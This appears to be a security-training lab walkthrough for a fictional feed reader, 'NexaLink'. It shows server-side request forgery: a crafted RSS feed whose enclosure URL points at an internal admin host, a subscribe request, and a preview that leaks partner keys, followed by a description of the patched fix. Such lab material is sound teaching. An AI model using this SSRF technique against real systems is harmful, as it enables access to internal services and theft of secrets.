# DOC-04 · Enclosures nobody checked

**Account:** `maya.chen` · **App:** http://127.0.0.1:9080 · **Dashboard:** http://127.0.0.1:9090

## 1. See the feature work

1. Open **Feeds** and pick a feed whose items have media (*Vidcast · Supply Chain Hour*). Each item with an
   enclosure has a **Media preview** button (`/feeds/<id>/items/<item>/media`): the feeds service fetches the
   enclosure's URL and shows the picture, the start of a text file, or the file's details (or the HTTP status when
   the publisher's media host has no such file).
2. Feeds from any public website can be followed: **Discover from a website** lists the feeds a page announces, and
   **Subscribe** adds one. The feed's address is checked when you subscribe (an internal address is refused).

## 2. Write a feed of your own

On the dashboard's **Exploit server** page, create `/dock.xml` with `Content-Type: application/rss+xml` and:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<rss version="2.0"><channel><title>Dock talk</title><link>http://exploit.oast.test/</link>
<description>Episodes</description>
<item><title>Episode 1</title><link>http://exploit.oast.test/ep1</link><guid>ep1</guid>
<enclosure url="http://admin.nexalink.internal/partners/syndication" type="audio/mpeg" length="1024"/></item>
</channel></rss>
```

## 3. Subscribe, then preview

Subscribe to it (from discovery on a page that links it, or directly):

```
POST /feeds/subscribe
feed_url=http://exploit.oast.test/dock.xml&csrf_token=<token>
```

The feed's address is public, so it is accepted; feedparser reads the item and its enclosure, and NexaLink stores the
enclosure URL as it was written. Open the new feed and press **Media preview** on *Episode 1*. The feeds service
fetches `http://admin.nexalink.internal/partners/syndication` with `requests.get` and, since the answer is text, shows
its start: *Partner syndication keys … <key>*. The dashboard marks the lab solved.

## 4. What the patched build does

The patched build sends every address taken from a document through `safe_fetch` when it is used (rule R9). The
preview shows *We couldn't fetch that URL.*, and the dashboard shows the attempt as blocked. Enclosures on public
hosts (pictures, audio) preview as before.
